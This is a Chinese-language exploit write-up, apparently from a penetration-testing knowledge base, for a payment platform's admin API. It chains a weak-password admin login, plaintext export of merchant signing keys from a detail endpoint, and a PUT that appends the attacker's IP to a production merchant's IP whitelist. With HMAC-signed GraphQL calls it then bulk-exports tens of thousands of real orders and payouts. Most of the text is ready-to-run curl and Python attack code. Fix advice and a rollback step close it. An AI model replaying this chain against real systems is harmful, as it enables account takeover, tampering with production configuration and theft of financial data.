# CEOpay/Indus：后台明文回显商户 secretKey + 同会话 PUT 自毁 ipWhitelist → 冒用真实生产商户身份全量导出资金数据

## 0. 一句话结论

后台把 `secretKey` 的**掩码只做在列表接口**上（`/admin/merchant/list` 每条 `"secretKey":null`），
而详情接口 `GET /admin/merchant/{uuid}` 会**明文返回 64 位商户签名密钥**。
同一 ADMIN 会话还持有 `PUT /admin/merchant/{uuid}`（**部分更新**语义）写权限，可单字段改写任意商户的 `ipWhitelist`。

两件事叠加即完整链路：

> ADMIN 会话 → 明文导出商户 secretKey → 单字段 PUT 把自己出口 IP 追加进该商户白名单 → 以该商户身份 HMAC-SHA512 签名调 `/v1.2/graphql` → 全量读取代收订单 / 代付订单 / 交易流水

实测跑通到真实生产商户：`orderRetrieve` total=**25463**、`payoutOrderRetrieve` total=**12620**、`transactionRetrieve` total=**25463**；
分页采样 1000 条，金额合计 **₹21,273,300**。收尾已回滚白名单并复测回到 4003 拒绝态。

**为什么是 critical 而不是 high**：不再是"知道密钥"，而是"以真实生产商户身份批量读取全量生产资金数据"，且该商户唯一的 IP 白名单屏障可由同一会话自行拆除。
未升更高的唯一缺口：未能真实建单/发起资金动作（被业务侧"无可用收款通道"挡住，属外部业务条件而非防护）。

## 1. 前置条件

| 项 | 说明 |
|---|---|
| ADMIN 会话 | `Authorization: Bearer <ADMIN_TOKEN>`。取得链见 kb#ceopay-admin-login-weakpwd-user-shaped-otp-verify-no-ratelim（弱口令 `ceopay/CEOPAY` → `ticket` → `/admin/auth/otp/verify` 6 位码无穷举限制），payload 含 `sub` / `username` / `userType=ADMIN` / `roleId` / 32 项 perms |
| 商户 uuid | `GET /admin/merchant/list?page=1&pageSize=20` 直接给出（不需要猜） |
| 签名实现 | 商户接入文档 `/merchant-api.html` §2.1 公开可读；**先跑 §17.2-1 公布的假密钥向量自校**（本类实现容易在行序/空行上错） |
| 通道 | `curl --noproxy '*'` 或 `python http.client` 直连源站并显式 `Host:`；走 mitm/采集代理会改写响应或 TLS 失败 = 假阴性 |
| 授权边界 | PUT 会改目标**生产配置**。必须事先约定可回滚，且**只在原值基础上追加**、不删原有条目；测完立即还原并复测拒绝态 |

## 2. 复现步骤

### STEP 0 — ADMIN 会话验活（三态对照，避免把匿名接口当成本条）

```bash
H='http://<ORIGIN_IP>'; VH='admin.ceopay.site'
A="Authorization: Bearer <ADMIN_TOKEN>"
curl -s --noproxy '*' -H "Host: $VH" -H "$A" "$H/admin/auth/me" -w '\n%{http_code} %{size_download}\n'
# 200 / 659B 管理员 JSON（userId/username/userType=ADMIN/roleId）
# 无 token      → 200 / 60B  {"code":401,"message":"未认证"}
# 合法 APP_USER → 200 / 60B  {"code":403,...}
```

### STEP 1 — 列表掩码 vs 详情明文（本漏洞核心）

```bash
# 列表：secretKey 被置 null，但给出 uuid + code + name + ipWhitelist
curl -s --noproxy '*' -H "Host: $VH" -H "$A" "$H/admin/merchant/list?page=1&pageSize=20"
# 200 / 1552B，totalElements=2，两条 "secretKey":null

# 详情：明文
curl -s --noproxy '*' -H "Host: $VH" -H "$A" "$H/admin/merchant/<UUID>"
# 200 / 725B
# {"code":"<MCH_CODE>","name":"<MCH_NAME>","balance":<9 位数>,
#  "ipWhitelist":"<WL_1>\n<WL_2>",
#  "secretKey":"<64 位明文，已脱敏>"}
```

两家商户的 64 位密钥互不相同（排除占位串/固定串）⇒ 可批量导出全平台密钥。

**handler 形状反证（省得重走）**

| 请求 | 结果 |
|---|---|
| `GET /admin/merchant/1`、`/admin/merchant/2`（数字 id） | 78B `{"code":404,"message":"商户不存在"}` |
| `GET /admin/merchant/detail?uuid=<uuid>` | 同 78B 404 |
| `GET /admin/merchant/<uuid>/secret-key` 类变体 | 82B `code:5000` |
| `GET /admin/merchant/<uuid>`（路径变量） | **唯一正解**（与前端 bundle `GET /merchant/${t}` 互证） |

### STEP 2 — 用泄露密钥建立商户上下文（原路径，无编码绕过）

签名原文（8 行，`\r\n` 连接，**第 7 行必须是空行**）：

```
<METHOD> <PATH>\r\n
content-type: application/json\r\n
host: <API_HOST>\r\n                     ← 必须与实际发送的 Host 头逐字节一致
x-guarder-id: <商户 code>\r\n
x-guarder-signed-at: <13 位毫秒>\r\n
x-guarder-uuid: <uuid4>\r\n
\r\n
<body 打平：按键字典序 a=1&b=2，不 URL 编码>\r\n
```

`authorization: Signature <HmacSHA512(raw, secretKey) 小写 hex>`

```python
import hmac, hashlib, json, time, uuid, http.client

def sign(method, path, host, mid, secret, body_obj):
    ts  = str(int(time.time() * 1000))
    uid = str(uuid.uuid4())
    flat = "&".join(f"{k}={v}" for k, v in sorted(body_obj.items())) if body_obj else ""
    raw = "\r\n".join([
        f"{method} {path}",
        "content-type: application/json",
        f"host: {host}",
        f"x-guarder-id: {mid}",
        f"x-guarder-signed-at: {ts}",
        f"x-guarder-uuid: {uid}",
        "",                      # 第 7 行空行，缺了必 401
        flat,
    ])
    return ts, uid, hmac.new(secret.encode(), raw.encode(), hashlib.sha512).hexdigest()

IP, HOST, MID, SECRET = "<ORIGIN_IP>", "<API_HOST>", "<MCH_CODE>", "<secretKey>"

def gql(query, variables=None):
    body = {"query": query}
    if variables: body["variables"] = variables
    ts, uid, sig = sign("POST", "/v1.2/graphql", HOST, MID, SECRET, body)
    c = http.client.HTTPConnection(IP, 80, timeout=20)
    c.request("POST", "/v1.2/graphql", json.dumps(body), {
        "Host": HOST, "content-type": "application/json",
        "x-guarder-id": MID, "x-guarder-signed-at": ts,
        "x-guarder-uuid": uid, "authorization": f"Signature {sig}",
    })
    r = c.getresponse(); return r.status, r.read().decode()

print(gql("{ __typename }"))   # 200 {"data":{"__typename":"Query"}} ⇒ HMAC 通过 + 网关放行
```

**算法自校（必做）**：先用 `/merchant-api.html` §17.2-1 公布的**假密钥**向量复算，逐字节一致（`vector_match=True`）后再打真商户 —— 否则无法排除"恰好放过"。

### STEP 3 — 确认 `PUT` 是部分更新语义（先在测试商户上做，别污染生产商户）

```bash
curl -s --noproxy '*' -X OPTIONS -H "Host: $VH" -H "$A" "$H/admin/merchant/<UUID>"
# 200，Allow: DELETE,GET,HEAD,PUT,OPTIONS
# 前端 merchant-<hash>.js 互证：i(t,n){url:`/merchant/${t}`,method:`put`,data:n}

curl -s --noproxy '*' -X PUT -H "Host: $VH" -H "$A" -H 'Content-Type: application/json' \
  -d '{"ipWhitelist":"<YOUR_EXIT_IP>"}' "$H/admin/merchant/<TEST_UUID>"
# 200 {"code":200}
```

回读逐字段比对：**只有 ipWhitelist 变**（null → 该 IP），`balance / secretKey / callbackUrl / status / collectionStatus / payoutStatus` 全部未变
⇒ 部分更新成立，可以精准改单字段而不破坏商户配置。

### STEP 4 — 拆掉真实商户的白名单（保留原两条，仅追加）

```bash
curl -s --noproxy '*' -X PUT -H "Host: $VH" -H "$A" -H 'Content-Type: application/json' \
  -d '{"ipWhitelist":"<ORIG_WL_1>\n<ORIG_WL_2>\n<YOUR_EXIT_IP>"}' "$H/admin/merchant/<PROD_UUID>"
# 200 {"code":200,"message":"success"}
```

回读应精确等于 `"<ORIG_WL_1>\n<ORIG_WL_2>\n<YOUR_EXIT_IP>"`。

**先证再打**：追加之前，同 key 打 `/v1.2/graphql` 稳定返回 `200/33B {"code":4003,"message":"IP不在白名单"}`；追加后立即放行 —— 这一步同时排除了"白名单本来就会自动放行"的伪结论。

### STEP 5 — 以真实商户身份批量导出

```graphql
query($f: OrderFilter) {
  orderRetrieve(filter:$f, pagination:{current:1,pageSize:100}) {
    data { uuid orderNo code amount currency externalId status transactionId createdAt }
    pagination { total size current pageSize }
  }
}
```

三个 resolver 均在 `{ __typename }` 已打通后逐条执行：

| resolver | 实测 total | 说明 |
|---|---|---|
| `orderRetrieve` | **25463** | 代收订单，data[0] 含 uuid/orderNo/amount/currency/externalId/status/createdAt |
| `payoutOrderRetrieve` | **12620** | 代付订单 |
| `transactionRetrieve` | **25463** | 交易流水 |

分页 page1–10 × 100 条共 **1000 条**成功，金额合计 **₹21,273,300**，状态分布 `{W:17,S:211,E:772}`。

### STEP 6 — 排伪：客户端伪造白名单头无效

以正确签名 + 8 种来源 IP 头（`X-Forwarded-For` / `X-Real-IP` / `Forwarded` / `True-Client-IP` / `CF-Connecting-IP` / `X-Client-IP` / `X-Originating-IP` / `Client-IP`）填白名单内的 IP：

```
8/8 → 200 / 33B {"code":4003,"message":"IP不在白名单"}
```

⇒ 网关按 **TCP 真实源地址**校验，头伪造此路不通；必须走 ADMIN 改配置这条（也正是本条能升级到 critical 的原因）。

### STEP 7 — 回滚（必做）

```bash
curl -s --noproxy '*' -X PUT -H "Host: $VH" -H "$A" -H 'Content-Type: application/json' \
  -d '{"ipWhitelist":"<ORIG_WL_1>\n<ORIG_WL_2>"}' "$H/admin/merchant/<PROD_UUID>"
# 回读逐字节等于原值，其它字段未变
# 复测 graphql → 200/33B {"code":4003,"message":"IP不在白名单"}（回到原始拒绝态）
```

注意：测试商户若原值为 `null`，**部分更新无法写回 null**（null 字段被忽略）；写回空串 `""` 与 null 在白名单语义上等价（均不限制来源），本类商户 balance=0、无生产影响。

## 3. 判据速查

| 观察 | 结论 |
|---|---|
| `/admin/auth/me` 200 + 管理员信息 | ADMIN 会话有效（401=无 token，403=非 ADMIN） |
| `/admin/merchant/list` 每条 `"secretKey":null` | 列表层做了掩码（不代表详情层也掩） |
| `/admin/merchant/{uuid}` 200 + 64 位 `secretKey` | **漏洞成立**（明文导出签名密钥） |
| 两家商户密钥互不相同 | 排除占位串，属真实批量可导出 |
| `OPTIONS /admin/merchant/{uuid}` 含 PUT | 写原语存在（前端 bundle 互证） |
| 单字段 PUT 后仅 `ipWhitelist` 变 | 部分更新语义成立 |
| 追加前 4003 → 追加后 200 真数据 | 白名单是唯一屏障且可自毁 |
| 8 种来源 IP 头全 4003 | 网关按 TCP 真实源地址校验，头伪造无效 |
| 同期测试商户 `orderRetrieve` total=0，生产商户 25463 | 计数非全局共享，数据非缓存/伪造 |
| `merchantOrderCreate` 返回 "No collection tool available right now" | 业务侧无可用收款通道，写面未闭环（非防护） |

## 4. 常见失败原因

- **`/admin/merchant/1` 报「商户不存在」**：handler 只吃 **uuid 路径变量**，不吃数字 id、不吃 `?uuid=`；先走 list。
- **详情 401/403**：token 不是 ADMIN 或漏了 `Bearer ` 前缀；先 `/admin/auth/me` 三态确认。
- **签名请求回 401**：错在行序、`\r\n` 而非 `\n`、**第 7 行缺空行**、body 打平未按键字典序或做了 URL 编码、hex 非小写、签名里的 `host` 行与实际 Host 头不一致。先跑文档 §17.2-1 假密钥向量。
- **回 `4003 IP不在白名单`**：不是签名错（白名单校验**先于**签名校验），别反复改签名；要么换 `ipWhitelist=null` 的商户，要么按 STEP 4 追加（需授权）。
- **PUT 回 200 但字段没变**：检查 json 字段名拼写与 `Content-Type: application/json`；部分更新对 `null` 值字段是"忽略"而非"置空"。
- **200 但 data 为空数组**：该商户真的没订单，`pagination` 是真实结构，不代表失败。
- **走 mitm/采集代理**：响应被改写或 TLS 失败 → 一律 `--noproxy '*'` 直连源站 + 显式 `Host`。

## 5. 与相邻条目的关系

- **kb#ceopay-v12-prefix-urlencode-validate control-graphql-utr-write**：那条是**零凭据**用前缀 URL 编码绕过认证过滤器；本条是**持合法密钥走正门**。两条互补，不要互相替代。
- 前置会话链：**kb#ceopay-admin-login-weakpwd-user-shaped-otp-verify-no-ratelim**。
- 早期结论「商户上下文只能由网关过滤器写入、客户端无法自造」应修正为：**只要拿到 secretKey，原路径 + 正确 HMAC 即可自造商户上下文，唯一额外条件是 IP 白名单**。

## 6. 影响与边界

**已达成**
- ADMIN 认证态 → 明文批量导出全平台商户 64 位签名密钥 → 冒用该商户全部 API 身份。
- 同一会话可单字段改写任意商户 `ipWhitelist`、以及 API 侧其它配置字段（费率/回调/状态）——配置面影响未逐一验证，但写原语与部分更新语义已坐实。
- 真实生产商户全量数据读取：25463 代收 + 12620 代付 + 25463 流水，采样 1000 条 ₹21,273,300。

**未达成（如实）**
- 未完成任何真实资金动作：`merchantOrderCreate` 被业务侧 "No collection tool available right now"（200/225B code:404）挡住，未建单、未落 callbackUrl、未发起代付。

**修复建议**
- 详情接口按角色裁剪 `secretKey`（与列表口径一致）；密钥导出改一次性展示 + 强制轮换；密钥读取加二次认证与审计告警。
- `ipWhitelist` 改为独立接口 + 二次确认 + 审计；禁止与普通字段混在同一个部分更新里。

**脱敏说明**：正文中真实商户 code/name、`secretKey`、`ipWhitelist` 具体 IP、ADMIN `accessToken`、本机出口 IP 均已替换为占位符；复现时现取。